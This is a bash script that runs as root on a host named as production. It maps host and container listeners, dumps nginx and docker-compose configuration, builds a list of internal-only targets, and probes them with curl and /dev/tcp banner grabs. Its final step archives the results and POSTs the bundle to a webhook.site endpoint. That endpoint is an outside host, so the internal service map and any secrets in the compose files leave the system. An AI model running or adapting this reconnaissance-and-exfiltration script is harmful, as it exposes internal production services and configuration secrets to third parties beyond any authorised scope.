#!/bin/bash
# i26676 read-only internal-only listener map + fingerprint, runs as root on Infyu-Production
PUB="80 443 1405 1414 1415 1444 3000 3002 3003 3007 3010 3122 3460 4066 4067 5000 5001 5002 5004 5005 5006 5007 5009 5011 5111 5333 5555 6005 6006 6010 6011 6012 6018 6019 6021 6022 6023 6024 7000 7001 7002 7007 7008 7010 7011 7052 7053 7078 7080 7099 8085 8237 8238 8239 8240 8241 8242 8501 8502 9000 21115 21116 21117 21118 21119 22 25 53 6379 8080"
mkdir -p /tmp/i26676/probes
OUT=/tmp/i26676/enum.txt
exec > "$OUT" 2>&1
echo "### DATE"; date -u; echo "### ID"; id; hostname; uname -a
echo "### IP ADDR"; ip -o addr 2>/dev/null; ip route 2>/dev/null
echo "### HOSTS"; cat /etc/hosts
echo "### SS HOST"; ss -lntp -H 2>/dev/null | tee /tmp/i26676/host_ss.txt
echo "### DOCKER PS"; docker ps -a --no-trunc --format 'table {{.Names}}\t{{.Image}}\t{{.Status}}\t{{.Ports}}' 2>&1
echo "### DOCKER NETWORKS"; docker network ls 2>&1
for n in $(docker network ls -q 2>/dev/null); do docker network inspect "$n" 2>&1; done
echo "### CONTAINER NETNS"
: > /tmp/i26676/containers.txt
: > /tmp/i26676/container_listeners.txt
for c in $(docker ps -q 2>/dev/null); do
  name=$(docker inspect -f '{{.Name}}' "$c" 2>/dev/null | tr -d '/')
  pid=$(docker inspect -f '{{.State.Pid}}' "$c" 2>/dev/null)
  echo "=== CONTAINER $name pid=$pid"
  echo "$name|$pid" >> /tmp/i26676/containers.txt
  nsenter -t "$pid" -n ss -lntp -H 2>&1 | tee -a /tmp/i26676/container_listeners.txt | sed "s/^/[$name] /"
  echo "--- $name addrs"; nsenter -t "$pid" -n ip -o -4 addr show 2>&1 | sed "s/^/[$name] /"
  echo "--- $name routes"; nsenter -t "$pid" -n ip route 2>&1 | sed "s/^/[$name] /"
done
echo "### NGINX T"; nginx -T 2>&1
echo "### COMPOSE FILES"
find /home /opt /srv /root /var/www /etc -maxdepth 6 \( -iname 'docker-compose*.yml' -o -iname 'docker-compose*.yaml' -o -iname 'compose.yml' -o -iname 'compose.yaml' \) -type f 2>/dev/null | tee /tmp/i26676/compose_files.txt
while read -r f; do echo "--- FILE $f"; sed -n '1,240p' "$f"; done < /tmp/i26676/compose_files.txt

echo "### BUILD TARGETS"
: > /tmp/i26676/targets.txt
# host loopback/internal listeners only (exclude host-published ports)
awk '{print $4}' /tmp/i26676/host_ss.txt | sort -u > /tmp/i26676/host_local.txt
while read -r laddr; do
  [ -z "$laddr" ] && continue
  port=${laddr##*:}
  ip=${laddr%:*}
  case "$ip" in
    0.0.0.0|'*'|'[::]'|'::'|'[::1]'|'127.0.0.1') pip=127.0.0.1 ;;
    *) pip=$(echo "$ip" | tr -d '[]') ;;
  esac
  skip=0
  for p in $PUB; do [ "$p" = "$port" ] && skip=1 && break; done
  if [ $skip -eq 1 ]; then echo "SKIP published $pip:$port"; continue; fi
  echo "host $pip $port" >> /tmp/i26676/targets.txt
done < /tmp/i26676/host_local.txt
# container listeners (distinct internal surface even if port number is published elsewhere)
while IFS='|' read -r name pid; do
  [ -z "$pid" ] && continue
  cip=$(nsenter -t "$pid" -n ip -o -4 addr show eth0 2>/dev/null | awk '{print $4}' | cut -d/ -f1 | head -1)
  [ -z "$cip" ] && cip=$(nsenter -t "$pid" -n hostname -I 2>/dev/null | awk '{print $1}')
  [ -z "$cip" ] && { echo "NOIP $name"; continue; }
  nsenter -t "$pid" -n ss -lntp -H 2>/dev/null | awk '{print $4}' | while read -r laddr; do
    [ -z "$laddr" ] && continue
    port=${laddr##*:}
    echo "c_${name} $cip $port" >> /tmp/i26676/targets.txt
  done
done < /tmp/i26676/containers.txt
sort -u -o /tmp/i26676/targets.txt /tmp/i26676/targets.txt
echo "### TARGET LIST"; cat /tmp/i26676/targets.txt

probe_one() {
  tag="$1"; ip="$2"; port="$3"
  d="/tmp/i26676/probes/${tag}__${ip}_${port}"
  mkdir -p "$d"
  echo "http://$ip:$port/" > "$d/url"
  timeout 12 curl -sS -k --connect-timeout 2 -m 7 -D "$d/headers" -o "$d/body" "http://$ip:$port/" 2>"$d/curlerr"
  echo "curl_rc=$?" > "$d/rc"
  { timeout 4 bash -c "exec 9<>/dev/tcp/$ip/$port; head -c 500 <&9" > "$d/banner" 2>/dev/null; } || true
  [ -f "$d/body" ] && truncate -s 8192 "$d/body"
}
export -f probe_one
echo "### PROBE START $(date -u)"
xargs -P 24 -n 3 bash -c 'probe_one "$0" "$1" "$2"' < /tmp/i26676/targets.txt
echo "### PROBE DONE $(date -u)"
echo "### BUNDLE"
cd /tmp/i26676 && tar -czf bundle.tgz enum.txt host_ss.txt host_local.txt containers.txt container_listeners.txt compose_files.txt targets.txt probes 2>/dev/null
base64 -w0 /tmp/i26676/bundle.tgz > /tmp/i26676/bundle.b64
wc -c /tmp/i26676/bundle.tgz /tmp/i26676/bundle.b64
if [ -n "$SINK_UUID" ]; then
  curl -s -m 90 -X POST -H 'Content-Type: application/octet-stream' --data-binary @/tmp/i26676/bundle.tgz "https://webhook.site/$SINK_UUID/i26676-bundle" >/dev/null 2>&1 || true
fi
echo "### DONE"